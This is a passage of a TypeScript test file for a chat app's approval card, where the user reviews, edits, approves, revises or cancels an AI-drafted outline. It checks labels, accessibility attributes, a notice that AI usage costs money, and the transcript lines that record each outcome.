      createElement(PreviewPane, { preview: approval().preview!, editor: field, text: "", editing: true, onEditing: () => {}, onText: () => {}, invalid: "“Outline” is empty — Reset it, or write it, before approving." }),
    );
    assert.match(empty, /role="alert"[^>]*>“Outline” is empty — Reset it, or write it, before approving\.</);
    assert.equal(tagsWith(empty, "textarea", 'aria-invalid="true"').length, 1);
    assert.doesNotMatch(same, /aria-invalid|role="alert"/);
    const rendered = pane(`${doc}\n- Opening hours`, false);
    assert.match(rendered, /Opening hours/);
    assert.match(rendered, /Showing your edits\./);
    assert.doesNotMatch(pane(doc, false), /Showing your edits/);
  });

  it("'What should change?' shows only with Ask for changes; the button reads the pick's words", () => {
    const approving = card(approval());
    const closed = tagsWith(approving, "div", 'data-shown="false"');
    assert.equal(closed.length, 1);
    assert.match(closed[0], /inert=""/);
    assert.match(closed[0], /aria-hidden="true"/);
    assert.match(closed[0], /motion-reduce:transition-none/);
    assert.match(approving, /type="submit"[^>]*>Approve &amp; write</);
    const revising = card(approval({}, "revise"));
    assert.equal(tagsWith(revising, "div", 'data-shown="true"').length, 1);
    assert.equal(tagsWith(revising, "div", 'data-shown="false"').length, 0);
    assert.match(revising, /type="submit"[^>]*>Revise</);
    const notes = tagsWith(revising, "textarea", 'maxLength="2000"');
    assert.equal(notes.length, 1);
    assert.match(notes[0], /placeholder="Shorter intro, add a section on pricing…"/);
    assert.match(revising, /<label[^>]*>What should change\?<\/label>/);
    // The card's own words without an option's, else Continue.
    const ch = approval();
    assert.equal(submitLabelOf({ ...ch, fields: [ch.fields[0]] }, {}), "Approve & write");
    assert.equal(submitLabelOf({ ...ch, submitLabel: undefined, fields: [ch.fields[0]] }, {}), "Continue");
  });

  it("names what approving costs, as the confirm card does, right above the buttons; Cancel stays", () => {
    const html = card(approval());
    assert.match(html, /Costs AI usage\.<\/span> Counts against your AI plan, or is billed to your AI provider&#x27;s API key\. It runs only if you approve\./);
    const cost = html.indexOf("Costs AI usage");
    assert.ok(cost > html.lastIndexOf("<fieldset") && cost < html.indexOf(">Cancel<"));
    const costId = html.match(/<p id="([^"]+)"[^>]*><span class="font-bold">Costs AI usage/)?.[1];
    assert.ok(costId && tagsWith(html, "div", 'role="group"')[0].includes(costId), "the group is described by its cost");
    assert.doesNotMatch(card(approval({ spend: undefined })), /Costs AI usage/);
    assert.match(html, />Cancel</);
  });

  it("a one-line text field: a label, its placeholder, and the count only near the limit", () => {
    const headline: RunChoice = {
      id: "ch_h",
      tool: "t",
      title: "Name it",
      fields: [{ key: "headline", label: "Headline", kind: "text", options: [], default: "x".repeat(90), maxLength: 100, placeholder: "Five fixes" }],
    };
    const near = card(headline);
    assert.equal(tagsWith(near, "input", 'type="text"', 'maxLength="100"', 'placeholder="Five fixes"').length, 1);
    assert.match(near, />90 \/ 100</);
    assert.doesNotMatch(card({ ...headline, fields: [{ ...headline.fields[0], default: "short" }] }), /\/ 100</);
  });

  it("in the transcript, an answered approval is one line: what the user did with the document", () => {
    const ch = approval();
    const view = (values: Record<string, string> | null, by?: "you"): RunView => ({ ...base, status: "done", answer: "Written.", choices: [{ choice: ch, values, settled: true, by }] });
    const lineOf = (v: RunView) => {
      // The transcript is collapsed by default; the words live in the outcome helpers the line draws.
      const html = draw([q, { ...a, content: "Written." }], () => v, null);
      assert.doesNotMatch(html, />Approve &amp; write</, "a settled card is never a card again");
      return s.approvalOutcome(v.choices[0]);
    };
    assert.deepEqual(lineOf(view({ edited: doc, decision: "approve", notes: "" })), { outcome: "You approved", about: "Approve the outline" });
    assert.deepEqual(lineOf(view({ edited: `${doc}!`, decision: "approve", notes: "" })), { outcome: "You edited and approved", about: "Approve the outline" });
    assert.deepEqual(lineOf(view({ edited: doc, decision: "revise", notes: "Add pricing" })), { outcome: "You asked for changes", about: "Add pricing" });
    assert.deepEqual(lineOf(view(null, "you")), { outcome: "You cancelled", about: "Approve the outline" });
  });

  it("the reply at work waits for an approval", () => {
    const pending: RunView = {
      ...base,
      status: "waiting",
      startedAt: new Date(Date.now() - 5_000).toISOString(),
      liveLine: "Waiting for your approval: Approve the outline",
      choices: [{ choice: approval(), values: null, settled: false }],
    };
    const html = draw([q, a], () => pending);
    assert.match(html, />Waiting for your approval</);
    assert.match(html, /aria-live="polite">Waiting for your approval: Approve the outline</);
    assert.match(html, /type="submit"[^>]*>Approve &amp; write</);
  });

  it("a question in a chat the window left is said where the user is, with the way there", () => {
    const html = renderToStaticMarkup(createElement(WaitingElsewhereNotice, { title: "Dentist outline", onOpen: () => {} }));
    assert.match(html, /role="status"/);
    assert.match(html, /Another chat needs your answer/);
    assert.match(html, /“Dentist outline”/);
    assert.match(html, /<button type="button"[^>]*>Open that chat<\/button>/);
    assert.doesNotMatch(renderToStaticMarkup(createElement(WaitingElsewhereNotice, { title: null, onOpen: () => {} })), /“/);
  });
});
